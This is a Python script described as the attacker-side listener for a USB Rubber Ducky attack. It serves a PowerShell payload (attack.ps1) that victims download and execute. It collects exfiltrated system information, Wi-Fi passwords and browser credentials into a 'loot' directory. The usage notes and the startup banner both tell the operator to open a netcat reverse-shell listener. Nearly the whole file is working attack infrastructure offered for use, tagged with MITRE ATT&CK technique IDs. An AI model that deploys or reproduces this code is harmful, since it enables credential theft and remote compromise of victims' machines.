#!/usr/bin/env python3
# ========================================================
# USB Rubber Ducky - Attacker Listener Script
# ========================================================
#
# Description:
#   This script runs on the attacker's machine (e.g., Kali Linux)
#   and serves two purposes:
#
#   1. HTTP Server: Hosts the attack.ps1 PowerShell script that
#      the USB Rubber Ducky payload downloads and executes on the
#      target machine.
#
#   2. Exfiltration Receiver: Receives the stolen data (system
#      info, Wi-Fi passwords, browser credentials) via HTTP POST
#      from the target machine and saves it to a timestamped file.
#
# Usage:
#   1. Place attack.ps1 in the same directory as this script
#   2. Run: python3 listener.py
#   3. The server will start on port 8443 (configurable below)
#   4. In a separate terminal, start a netcat listener for the
#      reverse shell: nc -lvnp 4444
# ========================================================

import http.server
import os
import sys
from datetime import datetime

# -----------------------------------------------------------
# CONFIGURATION Update these values for your environment
# -----------------------------------------------------------

# Port to listen on for HTTP requests
# This must match the port in payload.dd and attack.ps1
LISTEN_PORT = 8443

# Directory where exfiltrated data will be saved
LOOT_DIR = "./loot"

# Directory where attack.ps1 is located (for serving to victim)
PAYLOAD_DIR = "."


class RubberDuckyHandler(http.server.SimpleHTTPRequestHandler):
    """
    Custom HTTP request handler for the Rubber Ducky attack.

    Handles two types of requests:
    - GET requests: Serves the attack.ps1 file to the victim machine
      when the Ducky payload requests it via DownloadString()
    - POST requests: Receives exfiltrated data from the victim
      machine and saves it to the loot directory

    MITRE ATT&CK: T1071.001 - Application Layer Protocol: Web
    The attacker uses standard HTTP to communicate with the
    compromised target, blending in with normal web traffic.
    """

    def do_GET(self):
        """
        Handle GET requests - serve the attack payload.

        When the USB Rubber Ducky executes the DuckyScript payload on
        the target, PowerShell uses IEX(New-Object Net.WebClient).
        DownloadString() to fetch attack.ps1 from this server.

        This method serves the attack.ps1 file when requested.
        """
        # Log the incoming request with source IP for tracking
        client_ip = self.client_address[0]
        print(f"\n[+] {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"[+] GET request from: {client_ip}")
        print(f"[+] Requested path: {self.path}")

        # Check if the victim is requesting the attack script
        if self.path == "/attack.ps1":
            payload_path = os.path.join(PAYLOAD_DIR, "attack.ps1")

            if os.path.exists(payload_path):
                print(f"[+] Serving attack.ps1 to {client_ip}")
                print("[+] *** TARGET HAS DOWNLOADED THE PAYLOAD ***")

                # Read the attack script content
                with open(payload_path, 'r', encoding='utf-8') as f:
                    content = f.read()

                # Send HTTP 200 response with the script content
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(content)))
                self.end_headers()
                self.wfile.write(content.encode('utf-8'))

                print(f"[+] Payload delivered successfully ({len(content)} bytes)")
            else:
                # attack.ps1 not found in the current directory
                print(f"[!] ERROR: attack.ps1 not found at {payload_path}")
                self.send_response(404)
                self.end_headers()
        else:
            # For any other GET request, return 404
            print(f"[-] Unknown path requested: {self.path}")
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        """
        Handle POST requests - receive exfiltrated data.

        When the attack.ps1 script on the target has finished
        harvesting credentials and system information, it sends
        all collected data to this server via an HTTP POST request.

        This method receives the data and saves it to a timestamped
        file in the loot directory for later analysis.

        MITRE ATT&CK: T1041 - Exfiltration Over C2 Channel
        """
        client_ip = self.client_address[0]
        print(f"\n[+] {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"[+] POST request from: {client_ip}")
        print(f"[+] Path: {self.path}")

        if self.path == "/exfil":
            # Read the content length to know how much data to expect
            content_length = int(self.headers.get('Content-Length', 0))
            print(f"[+] *** RECEIVING EXFILTRATED DATA ({content_length} bytes) ***")

            # Read the POST body containing the exfiltrated data
            post_data = self.rfile.read(content_length).decode('utf-8', errors='replace')

            # Create the loot directory if it doesn't exist
            os.makedirs(LOOT_DIR, exist_ok=True)

            # Save the data to a timestamped file for later analysis
            # Each exfiltration creates a unique file to avoid overwriting
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            loot_filename = f"loot_{client_ip}_{timestamp}.txt"
            loot_path = os.path.join(LOOT_DIR, loot_filename)

            with open(loot_path, 'w', encoding='utf-8') as f:
                f.write(post_data)

            print(f"[+] Data saved to: {loot_path}")
            print(f"[+] {'=' * 50}")
            print(f"[+] EXFILTRATED DATA PREVIEW:")
            print(f"[+] {'=' * 50}")

            # Print a preview of the exfiltrated data (first 2000 chars)
            preview = post_data[:2000]
            for line in preview.split('\n'):
                print(f"    {line}")

            if len(post_data) > 2000:
                print(f"\n    ... [{len(post_data) - 2000} more characters]")
                print(f"    See full data in: {loot_path}")

            print(f"[+] {'=' * 50}")

            # Send HTTP 200 response to confirm receipt
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Data received successfully")

        else:
            print(f"[-] Unknown POST path: {self.path}")
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *args):
        """
        Override the default logging to suppress standard HTTP
        request log lines. We handle our own logging in do_GET
        and do_POST for cleaner output.
        """
        pass


def print_banner():
    """Display a startup banner with configuration details."""
    banner = """
    ╔══════════════════════════════════════════════╗
    ║     USB RUBBER DUCKY - ATTACKER LISTENER     ║
    ╠══════════════════════════════════════════════╣
    ║  This script:                                ║
    ║  1. Serves attack.ps1 to victim (GET)        ║
    ║  2. Receives exfiltrated loot (POST)         ║
    ╚══════════════════════════════════════════════╝
    """
    print(banner)
    print(f"[*] Listener Port:    {LISTEN_PORT}")
    print(f"[*] Loot Directory:   {os.path.abspath(LOOT_DIR)}")
    print(f"[*] Payload File:     {os.path.abspath(os.path.join(PAYLOAD_DIR, 'attack.ps1'))}")
    print()

    # Check if attack.ps1 exists
    payload_path = os.path.join(PAYLOAD_DIR, "attack.ps1")
    if os.path.exists(payload_path):
        size = os.path.getsize(payload_path)
        print(f"[+] attack.ps1 found ({size} bytes) - ready to serve")
    else:
        print(f"[!] WARNING: attack.ps1 not found in {PAYLOAD_DIR}")
        print(f"[!] Place attack.ps1 in the same directory as this script")

    print()
    print(f"[*] REMINDER: Start a reverse shell listener in another terminal:")
    print(f"[*]   nc -lvnp 4444")
    print()
    print(f"[*] Waiting for connections on port {LISTEN_PORT}...")
    print(f"[*] Press Ctrl+C to stop the listener")
    print()


def main():
    """
    Main function - starts the HTTP listener server.

    The server binds to all interfaces (0.0.0.0) so it can
    receive connections from the victim machine on the network.
    """
    print_banner()

    try:
        # Create the HTTP server bound to all interfaces
        # This allows the victim machine to connect from any network
        server = http.server.HTTPServer(
            ("0.0.0.0", LISTEN_PORT),
            RubberDuckyHandler
        )

        print(f"[+] HTTP server started on 0.0.0.0:{LISTEN_PORT}")
        print()

        # Run the server indefinitely until Ctrl+C is pressed
        server.serve_forever()

    except KeyboardInterrupt:
        # Handle graceful shutdown on Ctrl+C
        print(f"\n[*] Listener stopped by user")
        print(f"[*] Exfiltrated loot files are in: {os.path.abspath(LOOT_DIR)}")
        server.server_close()
        sys.exit(0)

    except PermissionError:
        # Port may already be in use or require root privileges
        print(f"\n[!] ERROR: Permission denied on port {LISTEN_PORT}")
        print(f"[!] Try running with sudo or use a port above 1024")
        sys.exit(1)

    except OSError as e:
        print(f"\n[!] ERROR: {e}")
        print(f"[!] The port {LISTEN_PORT} may already be in use")
        sys.exit(1)



if __name__ == "__main__":
    main()
